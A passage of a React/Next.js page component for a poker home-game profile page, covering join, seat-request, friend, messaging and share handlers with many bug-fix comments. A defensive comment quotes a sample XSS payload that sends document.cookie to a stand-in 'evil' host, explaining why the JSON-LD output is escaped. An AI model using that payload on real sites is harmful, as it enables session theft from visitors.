      // BUG-FIX: was /login, must be /auth/login per canonical auth route
      const returnTo = '/hub/home-games/'+encodedSlug+'?src='+encodeURIComponent(sourceLabel());
      joinLockRef.current = false;
      router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
      return;
    }

    // Validate token BEFORE setting busy so we can early-return without leaking busy state
    let token;
    try { token = await getAccessToken(); }
    catch {
      joinLockRef.current=false;
      if (mounted.current) toast.error('Could Not Check Your Account. Try Again.');
      return;
    }
    if (!mounted.current) return;
    if (!token) {
      const returnTo = '/hub/home-games/'+encodedSlug+'?src='+encodeURIComponent(sourceLabel());
      joinLockRef.current = false;
      router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
      return;
    }
    // data?.group is accessed via the prop — safe with optional chaining even if data is null.
    // The Join button only renders after the serverError guard passes (line ~533), so in practice
    // this handler is only reachable when data is a valid object.
    const grp = data?.group;
    // club_code only. invite_code is no longer served publicly (it is the
    // membership credential; club_code is the share code, and the live
    // join_home_group function redeems either). The old `grp?.id` tail sent a
    // raw UUID as a join code, which the proxy's code-shape validation
    // rejects — a guaranteed failure dressed as a fallback.
    const codeToUse = grp?.club_code || '';
    if (!codeToUse) {
      toast.error('Cannot Join: Group Code Unavailable.');
      joinLockRef.current = false;
      return;
    }

    // The database refuses a join request without the player age confirmation
    // (AGE_CONFIRMATION_REQUIRED); record it first so the request can succeed.
    try {
      await ensurePlayerAge(supabase, ageConfirmed);
    } catch (ageError) {
      toast.error(trustErrorMessage(ageError) || 'Confirm Your Age Before Joining.');
      joinLockRef.current = false;
      return;
    }

    if (!mounted.current) return;
    setJoinBusy(true); // Set AFTER all early-returns — guaranteed to reach finally
    try {
      const res = await fetch(`/api/commander/home-games/join/${encodeURIComponent(codeToUse)}`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`,
        },
      });

      const resData = await res.json().catch(() => ({}));
      if (!res.ok) {
        throw new Error((trustErrorCode(resData) === 'FEATURE_PAUSED' ? pausedMessage('joins') : trustErrorMessage(resData)) || resData.error || 'Failed To Join Group');
      }

      if (!mounted.current) return;
      const member=resData?.data?.membership || resData?.membership;
      const result=homeGameJoinOutcome(resData);
      if ((member?.group_id && member.group_id!==grp.id) || (member?.user_id && member.user_id!==currentUserId) ||
          (member?.status && resData?.status && member.status!==resData.status)) {
        toast.error('Membership Unconfirmed. Check My Home Games.');
        return;
      }
      if (result.state !== 'pending' && result.state !== 'joined') {
        toast.error(result.message);
        return;
      }
      membershipRevision.current++;
      setMemberStatus(result.state==='pending'?'pending':'approved');
      setMembershipError(false);
      if (result.state==='joined') recordOutcome('join');
      toast.success(result.message);
    } catch (err) {
      console.warn('Join Group error:', err);
      toast.error(err.message || 'Failed To Join Group.');
    } finally {
      setJoinBusy(false);
      joinLockRef.current = false;
    }
  };

  // Compute Host Reputation label + color from quality + vitality
  function getReputationBadge(quality, vitality) {
    const score = (quality || 0) * 0.6 + (vitality || 0) * 8; // weighted blend
    if (score >= 80) return { label: 'Elite Host', color: '#bfe6ff', bg: 'rgba(191,230,255,.12)', border: 'rgba(191,230,255,.3)' };
    if (score >= 55) return { label: 'Trusted Host', color: '#86DAFF', bg: 'rgba(134,218,255,.12)', border: 'rgba(134,218,255,.3)' };
    if (score >= 30) return { label: 'Active Host', color: '#22d3ee', bg: 'rgba(34,211,238,.12)', border: 'rgba(34,211,238,.3)' };
    if (score >= 10) return { label: 'New Host', color: '#94a3b8', bg: 'rgba(148,163,184,.08)', border: 'rgba(148,163,184,.2)' };
    return null; // don't show badge until there's any score
  }

  // ── Pick-a-Seat ──────────────────────────────────────────────────────────
  // Open the seat-picker overlay for a specific upcoming game. If the user
  // isn't signed in, bounce them to login with ?seatEvent=<id> in the return
  // URL so we can auto-open the picker on their way back.
  const openRequestSeat = async (gameObj) => {
    if (!gameObj || !gameObj.id) return;
    if (seatRequestsClosed(gameObj)) return toast.error('Seat Requests Closed');
    const token = await getAccessToken();
    if (!token) {
      const returnTo = seatDestination(gameObj.id);
      router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
      return;
    }
    setSeatRequestResult(null);
    setSeatRequestNote('');
    setSeatRequestGuestCount(0);
    setSeatRequestGuestNames('');
    setSeatEvent(gameObj);
  };

  const closeRequestSeat = () => {
    seatRequestGeneration.current++;
    setSeatEvent(null);
    setSeatRequestResult(null);
    setSeatRequestNote('');
    setSeatRequestGuestCount(0);
    setSeatRequestGuestNames('');
  };

  // Open the seat modal for a tournament card. TournamentList hands back its
  // own normalized record, so map it back to the original upcoming_games row
  // (which carries title / game_type / stakes for the modal header).
  const openRequestSeatForTournament = (t) => {
    if (!t?.id) return;
    const original = (data?.upcoming_games || []).find((g) => String(g.id) === String(t.id));
    openRequestSeat(original || t);
  };

  // Auto-open the seat picker after a post-login redirect. `?seatEvent=<id>`
  // in the URL means the user clicked Pick a Seat while signed out, logged
  // in, and came back. Match the id against the upcoming games list.
  //
  // BUG-FIX: this used to depend on `seatEvent` and rely on
  // window.history.replaceState() to clear the trigger. Native replaceState
  // does NOT update next/router's internal `query`, so router.query.seatEvent
  // still held the id — the moment the user closed the modal the effect
  // re-ran, saw `!seatEvent`, matched the same id and reopened it. The user
  // was trapped until a full page reload. Each id is now auto-opened at most
  // once per mount, so closing always sticks.
  const autoOpenedSeatIdsRef = useRef(new Set());
  useEffect(() => {
    const q = router?.query?.seatEvent;
    if (currentUserId === undefined || !q || typeof q !== 'string') return;
    if (autoOpenedSeatIdsRef.current.has(String(q))) return;
    const games = data?.upcoming_games || [];
    const match = games.find((g) => String(g.id) === String(q));
    autoOpenedSeatIdsRef.current.add(String(q));
    if (!match) {
      toast.error('This Game Is No Longer Available. Review The Current Schedule.');
      return;
    }
    if (!currentUserId) {
      const destination = seatDestination(q);
      router.push('/auth/login?redirect=' + encodeURIComponent(destination));
      return;
    }
    if (seatRequestsClosed(match)) toast.error('Seat Requests Closed');
    else setSeatEvent(match);
    // Clean the query string so a refresh doesn't re-open the modal.
    if (typeof window !== 'undefined' && window.history?.replaceState) {
      const cleanUrl = window.location.pathname;
      window.history.replaceState(null, '', cleanUrl);
    }
  }, [router?.query?.seatEvent, data?.upcoming_games, currentUserId, encodedSlug]);

  // ── Add Friend status ───────────────────────────────────────────────────────
  // Check friend status on mount, then allow sending a request (handler lives
  // below, after the guard — it isn't a hook).
  //
  // HOOKS-ORDER: this MUST stay above the `serverError || !data` early return.
  // Client-side navigation between two /hub/home-games/[slug] URLs re-renders
  // the same mounted component; if one render errors and the next doesn't, a
  // hook declared below the return changes the hook count and React throws
  // "Rendered fewer hooks than expected". Read host off `data` (the prop) so
  // it doesn't depend on the destructuring that happens after the guard.
  const hostIdForFriendCheck = data?.host?.id || null;
  useEffect(() => {
    if (!hostIdForFriendCheck || !currentUserId || currentUserId === hostIdForFriendCheck) return;
    let cancelled = false;
    (async () => {
      try {
        const token = await getAccessToken();
        if (!token) return;
        // audit F-05: this polled `action=status`, which did not exist until
        // 2026-08-12, and passed `user_id` where the action takes
        // `targetUserId`. friendState was therefore permanently 'none'.
        // The action returns {success, data:{status}}, not a bare {status}.
        const res = await fetch(
          `/api/friends?action=status&targetUserId=${encodeURIComponent(hostIdForFriendCheck)}`,
          { headers: { Authorization: `Bearer ${token}` } }
        );
        if (!res.ok) return;
        const json = await res.json().catch(() => ({}));
        if (cancelled) return;
        const st = json?.data?.status;
        if (st === 'friends') setFriendState('friends');
        else if (st === 'pending_outgoing' || st === 'pending_incoming') setFriendState('pending');
        else setFriendState('none');
      } catch { /* non-fatal */ }
    })();
    return () => { cancelled = true; };
  }, [hostIdForFriendCheck, currentUserId]);

  // ── Modal accessibility ─────────────────────────────────────────────────
  // All three dialogs on this page (vouchers, share, seat picker) declare
  // role="dialog" aria-modal="true" but had no keyboard handling at all: no
  // Escape, no focus move, no focus trap, no focus restore, no scroll lock.
  // Keyboard and screen-reader users could tab straight out of a dialog that
  // claims the rest of the page is inert, and could not dismiss it.
  //
  // HOOKS-ORDER: must stay above the `serverError || !data` early return.
  const modalRef = useRef(null);
  const prevFocusRef = useRef(null);
  const closeTopModalRef = useRef(() => {});
  const isModalOpen = vouchersModalOpen || shareModalOpen || !!seatEvent;

  // Kept in a ref so the keydown listener never needs re-binding.
  closeTopModalRef.current = () => {
    if (seatEvent) { closeRequestSeat(); return; }
    if (shareModalOpen) { setShareModalOpen(false); return; }
    if (vouchersModalOpen) { setVouchersModalOpen(false); }
  };

  useEffect(() => {
    if (!isModalOpen || typeof document === 'undefined') return;

    const FOCUSABLE = 'a[href],button:not([disabled]),textarea:not([disabled]),input:not([disabled]),select:not([disabled]),[tabindex]:not([tabindex="-1"])';
    prevFocusRef.current = document.activeElement;

    const node = modalRef.current;
    if (node) {
      const first = node.querySelector(FOCUSABLE);
      try { (first || node).focus(); } catch { /* non-fatal */ }
    }

    const onKeyDown = (e) => {
      if (e.key === 'Escape') {
        e.preventDefault();
        closeTopModalRef.current();
        return;
      }
      if (e.key !== 'Tab') return;
      const n = modalRef.current;
      if (!n) return;
      const items = Array.from(n.querySelectorAll(FOCUSABLE));
      if (items.length === 0) {
        e.preventDefault();
        try { n.focus(); } catch { /* non-fatal */ }
        return;
      }
      const firstEl = items[0];
      const lastEl = items[items.length - 1];
      const active = document.activeElement;
      if (!n.contains(active)) {
        e.preventDefault();
        (e.shiftKey ? lastEl : firstEl).focus();
      } else if (e.shiftKey && active === firstEl) {
        e.preventDefault();
        lastEl.focus();
      } else if (!e.shiftKey && active === lastEl) {
        e.preventDefault();
        firstEl.focus();
      }
    };

    document.addEventListener('keydown', onKeyDown, true);
    const prevOverflow = document.body.style.overflow;
    document.body.style.overflow = 'hidden';

    return () => {
      document.removeEventListener('keydown', onKeyDown, true);
      document.body.style.overflow = prevOverflow;
      const prev = prevFocusRef.current;
      if (prev && typeof prev.focus === 'function') {
        try { prev.focus(); } catch { /* non-fatal */ }
      }
    };
  }, [isModalOpen]);

  // Server-error fallback (rare — API returned 5xx)
  if (serverError || !data) {
    return (
      <>
        <SEOHead title="Home Game - Temporarily Unavailable" description="We Couldn't Load This Page Right Now." noindex={true} />
        <div className="hgs-page">
          <UniversalHeader onMenuClick={() => setMenuOpen(true)} pageDepth={2} />
          <PokerNearMeFamilyNav />
          <main className="hgs-notfound" data-pnm-secondary-foundation="interaction-v1">
            {/* This line used to contract "could not" with an HTML entity.
                The Title Case fixer capitalised the letter that followed the
                entity, and the entity hid the result from review, so the page
                shipped a capital in the middle of a word. Written without the
                contraction it cannot happen again. The state itself is now
                printed into the painted Poker Near Me chassis like every
                other Home Games state. */}
            <PokerNearMeConsole
              crest="locator"
              eyebrow="Home Game"
              title="Temporarily Unavailable"
              titleAs="h1"
              titleId="hgs-server-error-title"
              pill="Retry"
              pillInk="blue"
              plates={{
                secondary: {
                  label: 'Try Again',
                  ink: 'silver',
                  onClick: () => router.reload(),
                  'aria-label': 'Reload This Home Game Page',
                },
                primary: {
                  label: 'Near Me',
                  ink: 'blue',
                  onClick: () => router.push('/hub/home-games/near-me'),
                  'aria-label': 'Find Home Games Near Me',
                },
              }}
            >
              <p className="pnc-copy pnc-copy--center" role="status">
                We Could Not Load This Home Game Right Now. Please Try Again In A Moment.
              </p>
            </PokerNearMeConsole>
          </main>
          <HamburgerMenu isOpen={menuOpen} onClose={() => setMenuOpen(false)} worldKey="hub" />
          <style suppressHydrationWarning dangerouslySetInnerHTML={{ __html: pageStyles }} />
        </div>
      </>
    );
  }

  const { page, group, host, upcoming_games = [], posts = [] } = data;
  const rating = data.rating_summary;
  const canonical = `/hub/home-games/${page.slug}`;
  const shareUrl = `${SITE_URL}${canonical}`;

  // AEO phase 3 (2026-09-18): one template, so a long group name plus a
  // long city ran past what a result shows and the city was what got cut.
  // Saturday Night Poker Club in Las Vegas rendered at 70.
  const metaTitle = firstThatFits([
    `${page.name} - Home Game${page.city ? ` In ${page.city}, ${page.state}` : ''}`,
    `${page.name}, Home Game${page.city ? ` In ${page.city}, ${page.state}` : ''}`,
    `${page.name}${page.city ? `, ${page.city}, ${page.state}` : ''}`,
    `${page.name}${page.state ? `, ${page.state}` : ''}`,
    `${page.name}`,
  ]);
  // A short operator note is an incomplete description, not a bad one: keep
  // their words and complete them from the record (homeGameSeo.mjs). This
  // page shipped "Weekly home game", sixteen characters, to Google.
  const metaDesc = homeGameDescription({
    name: page.name,
    city: page.city,
    state: page.state,
    description: group.description || page.description,
    stakesLine: formatStakesLine(group),
    schedule: formatSchedule(group),
  });

  const jsonLd = buildJsonLd(data);

  // bug-hunt-zero/B-SLUG-1: refactored to use the shared clipboard util.
  // The previous code awaited the promise (good) but had no execCommand
  // fallback, so non-secure / unfocused contexts always returned "Copy Failed"
  // even though the textarea-based fallback would have succeeded.
  const mayShare = async (eventId) => {
    const available = await verifiedShare(page,group,eventId,host?.id);
    if (!mounted.current) return false;
    if (!available) {
      setShareModalOpen(false);
      toast.error('Public Link Unavailable. Refresh The Listing And Try Again.');
    }
    return available;
  };
  const handleShare = async () => {
    if (await mayShare()) setShareModalOpen(true);
  };
  const copyShareUrl = async () => {
    if (!await mayShare()) return;
    const ok = await safeCopyToClipboard(shareUrl);
    setCopyState(ok ? 'Copied!' : 'Copy Failed');
    setTimeout(() => setCopyState(''), 2000);
  };

  const handleShareToFeed = async () => {
    const token = await getAccessToken();
    if (!token) {
      router.push('/auth/login?redirect=' + encodeURIComponent(canonical));
      return;
    }
    if (shareLock.current || sharePosted) return;
    shareLock.current = true;
    setSharing(true);
    try {
      if (!await mayShare()) return;
      // WIRING FIX: '/api/social/posts' has no handler (verified against the full repo),
      // so "Share to feed" 404'd every time and the caller's `if (res.ok)` silently
      // swallowed it. The real route is POST /api/social/create-post; link metadata
      // rides along in `metadata` since the handler has no link_* fields.
      const feedLink=shareUrl+'?src=social_page';
      const res = await fetch('/api/social/create-post', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
        body: JSON.stringify({
          content: `Check Out ${page.name} - A Poker Home Game! ${feedLink}`,
          content_type: 'text',
          visibility: 'public',
          metadata: {
            post_type: 'link',
            link_url: feedLink,
            link_title: page.name,
            link_description: 'Visit The Home Game Profile For Current Details.',
          },
        }),
      });
      const posted = await res.json().catch(() => null);
      if (res.ok && posted?.success === true) {
        setSharePosted(true);
        setTimeout(() => { setSharePosted(false); setShareModalOpen(false); }, 2000);
      } else {
        // Was a silent no-op on every non-2xx (expired session, validation,
        // 5xx) — the button simply did nothing and the user kept tapping it.
        toast.error(typeof posted?.error === 'string' ? posted.error : 'Could Not Confirm Your Post. Check Your Feed Before Retrying.');
      }
    } catch (err) {
      console.warn('Share to feed error:', err);
      toast.error('Could Not Post To Your Feed.');
    } finally {
      shareLock.current = false;
      setSharing(false);
    }
  };

  // ── Message Host ────────────────────────────────────────────────────────────
  // Opens a DM thread with the game host. Signed-in users go straight through;
  // anonymous visitors are bounced to login with ?redirect back here.
  const handleMessageHost = async () => {
    const hostId = host?.id;
    if (!hostId || messageLockRef.current) return;
    messageLockRef.current = true;
    setMessageBusy(true);
    try {
      const token = await getAccessToken();
      if (!mounted.current) return;
      if (!token) {
        const returnTo = typeof window !== 'undefined' ? window.location.pathname : `/hub/home-games/${page.slug}`;
        router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
        return;
      }
      const res = await fetch('/api/messenger/start-conversation', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
        body: JSON.stringify({
          otherUserId: hostId,
        }),
      });
      const json = await res.json().catch(() => ({}));
      if (!mounted.current) return;
      if (!res.ok || json?.success === false) {
        toast.error('Could Not Open The Host Conversation. Please Try Again Later.');
        return;
      }
      // API returns { conversationId } (camelCase) — not conversation_id
      const convId = json.conversationId || json.conversation_id || json.id;
      if (typeof convId === 'string' && /^[a-f0-9-]{36}$/i.test(convId)) {
        router.push(`/hub/messenger?conversation=${convId}&draft=Hi!+I'm+interested+in+joining+${encodeURIComponent(page.name)}.+Can+you+tell+me+more%3F`);
      } else {
        router.push(`/hub/messenger?recipientId=${hostId}&recipientName=${encodeURIComponent(host?.display_name || 'Host')}&draft=Hi!+I'm+interested+in+joining+${encodeURIComponent(page.name)}.+Can+you+tell+me+more%3F`);
      }
    } catch {
      if (!mounted.current) return;
      router.push(`/hub/messenger?recipientId=${hostId}&recipientName=${encodeURIComponent(host?.display_name || 'Host')}`);
    } finally {
      messageLockRef.current = false;
      if (mounted.current) setMessageBusy(false);
    }
  };

  const handleAddFriend = async () => {
    if (friendBusy || friendState !== 'none' || friendLockRef.current) return;
    friendLockRef.current = true;
    const token = await getAccessToken();
    if (!token) {
      const returnTo = typeof window !== 'undefined' ? window.location.pathname : `/hub/home-games/${page.slug}`;
      friendLockRef.current = false;
      router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
      return;
    }
    setFriendBusy(true);
    try {
      const res = await fetch('/api/friends', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
        // audit F-04: sent {action,to_user_id}; /api/friends requires
        // {friend_id} and 400s on anything else, so Add Friend never worked.
        body: JSON.stringify({ friend_id: host.id }),
      });
      const json = await res.json().catch(() => ({}));
      if (res.ok && json.success) {
        setFriendState('pending');
      } else if (!res.ok) {
        toast.error(json.error || 'Could Not Send Friend Request.');
      }
    } catch (err) {
      console.warn('Add friend error:', err);
      toast.error('Could Not Send Friend Request. Resyncing State...');
      try {
        const res = await fetch(
          `/api/friends?action=status&targetUserId=${encodeURIComponent(host.id)}`,
          { headers: { Authorization: `Bearer ${token}` } }
        );
        if (res.ok) {
          const json = await res.json();
          const st = json?.data?.status;
          if (st === 'friends') setFriendState('friends');
          else if (st === 'pending_outgoing' || st === 'pending_incoming') setFriendState('pending');
          else setFriendState('none');
        }
      } catch (resyncError) {
        console.warn('Friend-state resync failed:', resyncError);
        toast.error('Friend Status Could Not Be Confirmed. Refresh This Page Before Retrying.');
      }
    } finally {
      setFriendBusy(false);
      friendLockRef.current = false;
    }
  };

  // ── Non-member seat request ─────────────────────────────────────────────
  // WIRING FIX: the seat grid rendered by HomeGamesSeatReservation is
  // member-gated (rpc_hg_list_tables_and_reservations), so a signed-in
  // non-member who clicked "Pick a Seat" hit "Follow or join this home game to
  // see the seat list" with no join, follow or request affordance anywhere in
  // the modal — the conversion funnel of this SEO page dead-ended. This posts
  // to the purpose-built public endpoint, which upserts a pending membership,
  // creates the RSVP (or waitlists it when the game is full) and notifies the
  // host by push + DM.
  const submitSeatRequest = async () => {
    if (!seatEvent?.id || seatRequestBusy || seatRequestLockRef.current) return;
    if (seatRequestsClosed(seatEvent)) {
      closeRequestSeat();
      return toast.error('Seat Requests Closed');
    }
    seatRequestLockRef.current = true;
    const generation = ++seatRequestGeneration.current;
    setSeatRequestBusy(true);
    try {
      const token = await getAccessToken();
      if (!token) {
        const returnTo = seatDestination(seatEvent.id);
        router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
        return;
      }
      if (!mounted.current || generation !== seatRequestGeneration.current) return;
      if (seatRequestsClosed(seatEvent)) throw new Error('Seat Requests Closed');
      const live=await readPublicRoom(page,group,host?.id);
      if (!mounted.current || generation !== seatRequestGeneration.current) return;
      if (!sameSeatOffer(seatEvent,live?.upcoming_games?.find(g=>g.id===seatEvent.id))) {
        throw new Error('Game Details Changed Or Could Not Be Verified. Refresh Before Requesting A Seat.');
      }
      await ensurePlayerAge(supabase, ageConfirmed);
      if (!mounted.current || generation !== seatRequestGeneration.current) return;
      if (seatRequestsClosed(seatEvent)) throw new Error('Seat Requests Closed');
      const note = seatRequestNote.trim().slice(0, 500);
      const rawGuestLimit = Number(seatEvent.guest_limit);
      const guestLimit = seatEvent.allow_guests === true
        ? (seatEvent.guest_limit == null || !Number.isFinite(rawGuestLimit)
          ? 10
          : Math.max(0, Math.min(10, Math.trunc(rawGuestLimit))))
        : 0;
      const bringingGuests = Math.min(
        Math.max(0, Math.trunc(Number(seatRequestGuestCount) || 0)),
        guestLimit
      );
      const guestNames = seatRequestGuestNames
        .split(',')
        .map((name) => name.trim().slice(0, 80))
        .filter(Boolean)
        .slice(0, bringingGuests);
      const res = await fetch(
        `/api/public/home-games/${encodeURIComponent(page.slug)}/events/${encodeURIComponent(seatEvent.id)}/request-seat`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
          body: JSON.stringify({
            message: note || null,
            bringing_guests: bringingGuests,
            guest_names: guestNames,
          }),
        }
      );
      const json = await res.json().catch(() => ({}));
      if (!res.ok || !json.success) {
        throw new Error(trustErrorMessage(json) || (typeof json.error === 'string' && json.error) || 'Could Not Send Your Seat Request.');
      }
      if (!mounted.current || generation !== seatRequestGeneration.current) return;
      const receipt = seatReceipt(json,seatEvent.id);
      if (!receipt) throw new Error('Request Unconfirmed. Check With The Host Before Retrying.');
      const {response,membership} = receipt;
      setSeatRequestResult(receipt);
      if (receipt.confirmed) recordOutcome('rsvp',seatEvent.id);
      // Meta Pixel Lead: a player asked the host for a seat.
      import('../../../src/lib/meta/pixel').then((m) => m.trackMetaLead('home_game_seat_request')).catch(() => {});
      membershipRevision.current++;
      setMembershipError(false);
      setMemberStatus(membership==='active'?'approved':membership);
      toast.success(
        response === 'waitlist'
          ? 'You Are On The Waitlist.'
          : receipt.confirmed ? 'Seat Confirmed.' : 'Seat Request Sent.'
      );
    } catch (err) {
      if (!mounted.current || generation !== seatRequestGeneration.current) return;
      console.warn('Seat request error:', err);
      toast.error(trustErrorMessage(err) || err.message || 'Could Not Send Your Seat Request.');
    } finally {
      seatRequestLockRef.current = false;
      setSeatRequestBusy(false);
    }
  };

  const isOwnerViewing = !!currentUserId && (currentUserId === host?.id || currentUserId === group?.owner_id);

  // Membership gate for the live seat grid. GET /api/home-games/tables goes
  // through rpc_hg_list_tables_and_reservations, which is member-only.
  // The host/owner is included explicitly: owners do not always have a
  // commander_home_members row (see the same note in ./[slug]/dashboard.js),
  // so gating on memberStatus alone offered the host a "Request a Seat"
  // panel — which would file a pending membership request against their own
  // group — instead of the seat grid they saw before.
  const canSeeSeatList = isOwnerViewing
    || ['active', 'approved', 'owner', 'host'].includes(memberStatus);
  const selectedGuestLimitValue = Number(seatEvent?.guest_limit);
  const selectedGuestLimit = seatEvent?.allow_guests === true
    ? (seatEvent?.guest_limit == null || !Number.isFinite(selectedGuestLimitValue)
      ? 10
      : Math.max(0, Math.min(10, Math.trunc(selectedGuestLimitValue))))
    : 0;

  return (
    <>
      {/*
        INDEXING (audit 2026-08-12, finding C-3): `noindex` MUST be passed as a
        prop here, never emitted as a sibling <meta name="robots"> below.

        next/head de-duplicates <meta> by `name` and keeps the FIRST
        occurrence. SEOHead renders before this page's own <Head>, and when
        its `noindex` prop is falsy it unconditionally emits
        "index, follow, max-image-preview:large, ...". So the child
        "noindex, nofollow" tag was always discarded, and every PRIVATE home
        group's page was served to Google with index,follow.
      */}
      <SEOHead
        title={metaTitle}
        description={metaDesc}
        canonical={canonical}
        ogImage={
          page.cover_url
          || page.avatar_url
          || (!group.is_private && page.slug ? `https://smarter.poker/api/public/home-games/${encodeURIComponent(page.slug)}/og` : null)
          || `https://smarter.poker/api/og/tool-card?tool=pnm&title=${encodeURIComponent(page.name || 'Poker Home Game')}&statLabel=HOME%20GAME&statValue=${encodeURIComponent(page.city && page.state ? `${page.city}, ${page.state}` : 'PRIVATE CLUB')}`
        }
        noindex={!!group.is_private}
      />
      <Head>
        {jsonLd.map((entry, i) => (
          <script
            key={i}
            type="application/ld+json"
            // F119: JSON.stringify does NOT escape '</script>'. Group fields
            // (name, description, host.display_name, game title/description)
            // are user-authored. Without escaping, a host can inject
            //   My Club</script><img src=x onerror=fetch('//evil/'+document.cookie)>
            // as their group name and every visitor to the public slug page
            // — including unauthenticated users — executes the payload.
            // Escape '<' -> '\u003c'; both are valid JSON, but the escaped
            // form can't terminate the <script> tag.
            dangerouslySetInnerHTML={{
              __html: JSON.stringify(entry).replace(/</g, '\\u003c')
            }}
          />
        ))}
      </Head>
      <div className="hgs-page">
        <UniversalHeader
          onMenuClick={() => setMenuOpen(true)}
          pageDepth={2}
          onBackClick={() => {
            if (typeof window !== 'undefined' && window.history.length > 1) {
              router.back();
            } else {
              router.push('/hub/home-games');
            }
          }}
        />
        <PokerNearMeFamilyNav />
        <div className="smarterdesign pnm-sd-top">
          <PnmImageHeader route="home-games" title="Home Game" heading="p" />
        </div>

        <main data-pnm-secondary-foundation="interaction-v1">

        <DeepRouteSignalDeck
          eyebrow="Private Game Network"
          title={page.name}
          description={group.description || page.description || `A Player-Led Poker Community${page.city ? ` In ${page.city}, ${page.state}` : ''}.`}
          image={page.cover_url || page.avatar_url}
          imageAlt={page.name + ' Home Game'}
          kind="home_game"
          breadcrumbs={[
            { label: 'Poker Near Me', href: '/hub/poker-near-me/lobby' },
            { label: 'Home Games', href: '/hub/home-games' },
            ...(page.state ? [{ label: page.state, href: `/hub/home-games/in/${stateCodeToSlug(page.state)}` }] : []),
            ...(page.state && page.city ? [{ label: page.city, href: `/hub/home-games/in/${stateCodeToSlug(page.state)}/${cityTitleToSlug(page.city)}` }] : []),
            { label: page.name },
          ]}
          status={upcoming_games.length > 0 ? `${upcoming_games.length} Upcoming ${upcoming_games.length === 1 ? 'game' : 'games'}` : 'Community Profile Available'}
          statusTone={upcoming_games.length > 0 ? 'live' : 'neutral'}
          freshness={{ label: 'Current Public Community Record' }}
          metrics={[
            { label: 'Location', value: page.city ? `${page.city}, ${page.state}` : 'Location Shared By Host' },
            { label: 'Members', value: group.member_count || 0 },
            { label: 'Followers', value: followerCount },
            { label: 'Games Hosted', value: group.games_hosted || 0 },
            { label: 'Cadence', value: FREQUENCY_LABELS[group.frequency] || group.frequency || 'Host Scheduled' },
          ]}
          actions={(
            <>
              <button type="button" className={isFollowing || followPending ? 'is-active' : ''} onClick={handleFollowToggle} disabled={followBusy}>
                {isFollowing ? 'Following' : followPending ? 'Requested' : 'Follow Game'}
              </button>
              {!group.is_private && <button type="button" onClick={handleShare}>Share Profile</button>}
            </>
          )}
        />

        <PokerNearMeRecentRail currentHref={canonical} />

        <div className="hgs-header">
          <div className="hgs-avatar">
            {safeImageUrl(page.avatar_url) ? (
              <img src={safeImageUrl(page.avatar_url)} alt="" loading="eager" />
            ) : (
              <div className="hgs-avatar-fallback">{(page.name || 'H')[0]}</div>
            )}
          </div>
          <div className="hgs-header-info">
            <h2 className="hgs-name">{page.name}</h2>
            <VerifiedHostBadge row={group} size="large" />
            <p className="hgs-meta">
              {page.city ? `${page.city}, ${page.state}` : 'Private Home Game'}
              {host?.display_name ? ` · Hosted By ${host.display_name}` : ''}
            </p>
            <div className="hgs-stats">
              <span><strong>{group.member_count}</strong> {group.member_count === 1 ? 'Member' : 'Members'}</span>
              <span><strong>{followerCount}</strong> {followerCount === 1 ? 'Follower' : 'Followers'}</span>
              <span><strong>{group.games_hosted}</strong> Games Hosted</span>
              {rating && <span><strong>{rating.average}</strong> Average From {rating.count} Player Reviews</span>}
              {vouchCount > 0 && (
                <button
                  className="hgs-vouch-count-btn"
                  onClick={() => setVouchersModalOpen(true)}
                  title="See Who Vouched For This Game"
                >
                  <svg width="13" height="13" viewBox="0 0 24 24" fill="currentColor" style={{flexShrink:0}}><path d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" fill="none" stroke="currentColor" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"/></svg>
                  <strong>{vouchCount}</strong> {vouchCount === 1 ? 'Player' : 'Players'} Vouched
                </button>
              )}
            </div>
            <HostReliabilityChip reliability={data.host_reliability} />
            {(() => {
              // Single call — avoids double computation (was previously called twice).
              const rep = getReputationBadge(qualityScore, vitalityScore);
              if (!rep) return null;
              return (
                <div className="hgs-rep-badge" style={{ color: rep.color, background: rep.bg, border: `1px solid ${rep.border}` }}>
                  <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.5"><path d="M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z"/></svg>
                  {rep.label}
                </div>
              );
            })()}
          </div>
          <p className="hgs-next-note">The Map Shows A General Location. Contact The Host Directly For The Address.</p>
          <div className="hgs-cta-row" id="home-actions">
            {/* Host Dashboard had no entry point anywhere in the app — a host
                could only reach their own dashboard by typing the /dashboard
                suffix. Owners and co-hosts get it as the primary action. */}
            {(isOwnerViewing || isCoHost) && (
              <Link href={`/hub/home-games/${page.slug}/dashboard`} className="hgs-primary-btn">
                Host Dashboard
              </Link>
            )}
            {currentUserId && !isOwnerViewing && !['banned', 'pending', 'active', 'approved'].includes(memberStatus) && (
              <div style={{ flexBasis: '100%', maxWidth: '100%' }}>
                <AgeConfirmation checked={ageConfirmed} onChange={setAgeConfirmed} />
              </div>
            )}
            {!isOwnerViewing && <PaymentSafetyNotice />}
            {memberStatus === 'banned' ? null : (
              <button
                className={memberStatus === 'active' || memberStatus === 'approved' ? 'hgs-ghost-btn' : 'hgs-primary-btn'}
                onClick={handleJoinGroup}
                disabled={joinBusy || memberStatus === 'active' || memberStatus === 'approved' || memberStatus === 'pending'}
                title={memberStatus === 'pending' ? 'Request Pending' : ''}
              >
                {joinBusy ? tr('Requesting...') :
                 memberStatus === 'pending' ? tr('Request Pending') :
                 (memberStatus === 'active' || memberStatus === 'approved') ? '✓ ' + tr('Member') :
                 tr('Join Group')}
              </button>
            )}
            {currentUserId && !isOwnerViewing && data?.group?.id && (
              <div style={{ flexBasis: '100%', maxWidth: '100%', order: 99 }}>
                <ReportHomeGame groupId={data.group.id} target="listing" />
              </div>
            )}
